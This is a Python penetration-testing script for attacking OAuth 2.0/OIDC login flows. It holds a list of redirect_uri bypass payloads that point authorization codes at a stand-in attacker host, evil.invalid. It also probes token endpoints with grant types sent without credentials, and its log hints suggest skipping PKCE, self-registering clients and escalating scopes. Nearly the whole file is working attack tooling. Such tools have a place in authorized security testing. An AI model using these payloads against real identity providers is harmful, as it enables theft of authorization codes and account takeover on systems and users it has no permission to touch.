#!/usr/bin/env python3
"""offensive-oauth - OAuth 2.0 / OIDC flow testing.

Builds the authorize URL with the redirect/scope tricks that still pay (open
redirect chain, localhost, custom scheme, scope escalation, prompt=none), checks
whether PKCE is enforced, and probes the token endpoint for the grant types the
client is allowed to use.
"""
import argparse
import json
import os
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

REDIRECT_TRICKS = [
    "https://client.tld/callback/../evil",
    "https://client.tld/callback?next=https://evil.invalid",
    "https://client.tld.evil.invalid/callback",
    "https://client.tld@evil.invalid/callback",
    "https://client.tld/callback%23@evil.invalid",
    "http://localhost:8080/callback",
    "myapp://callback",
    "https://client.tld/callback/evil",
]


def discovery(issuer, timeout):
    for path in ("/.well-known/openid-configuration",
                 "/.well-known/oauth-authorization-server"):
        r = net.get(issuer.rstrip("/") + path, timeout=timeout)
        if r.status == 200:
            try:
                return json.loads(r.text), issuer + path
            except Exception:
                pass
    return {}, None


def authorize(base, client, redirect, scope, extra=""):
    q = {"client_id": client, "response_type": "code", "redirect_uri": redirect,
         "scope": scope}
    return base + "?" + urllib.parse.urlencode(q) + extra


def token_probe(url, client, timeout):
    """Coba grant_type tanpa kredensial: banyak server balas error informatif."""
    out = {}
    for grant in ("client_credentials", "password", "refresh_token",
                  "urn:ietf:params:oauth:grant-type:device_code"):
        body = urllib.parse.urlencode({"grant_type": grant, "client_id": client,
                                       "scope": "openid"})
        r = net.post(url, data=body,
                     headers={"Content-Type": "application/x-www-form-urlencoded"},
                     timeout=timeout)
        try:
            doc = json.loads(r.text)
            out[grant] = (r.status, doc.get("error"), doc.get("error_description", "")[:60])
        except Exception:
            out[grant] = (r.status, None, r.text[:60])
    return out


def run(a):
    log.banner("oauth")
    if a.issuer:
        doc, where = discovery(a.issuer, a.timeout)
        if doc:
            log.ok(f"discovery: {where}")
            for k in ("authorization_endpoint", "token_endpoint", "registration_endpoint",
                      "code_challenge_methods_supported", "grant_types_supported"):
                if doc.get(k):
                    log.raw(f"    {k}: {doc[k]}")
            pkce = doc.get("code_challenge_methods_supported") or []
            if not pkce:
                log.warn("PKCE tidak diiklankan -> coba flow tanpa code_challenge")
            if doc.get("registration_endpoint"):
                log.warn("dynamic client registration terbuka -> daftarkan client sendiri")

    if a.client and a.authorize:
        base = a.authorize
        print()
        for trick in REDIRECT_TRICKS:
            url = authorize(base, a.client, trick, a.scope or "openid")
            log.raw("  " + url)

    if a.client and a.token and a.probe:
        print()
        log.info("token endpoint probe (tanpa kredensial)")
        for grant, (status, err, desc) in token_probe(a.token, a.client, a.timeout).items():
            log.ok(f"{grant:<40} {status} {err or ''} {desc}")

    log.info("cek: apakah authorization code bisa dipakai 2x, apakah token "
             "diterima tanpa client_secret (public client), apakah scope naik "
             "diterima")
    if a.evidence:
        log.evidence(a.evidence, "oauth.jsonl", {"issuer": a.issuer, "client": a.client})
    return 0


def add_args(p):
    p.add_argument("--issuer", default="", help="https://login.microsoftonline.com/<tenant>/v2.0")
    p.add_argument("--authorize", default="", help="authorization_endpoint")
    p.add_argument("--token", default="", help="token_endpoint")
    p.add_argument("--client", default="")
    p.add_argument("--scope", default="")
    p.add_argument("--probe", action="store_true")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_oauth", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
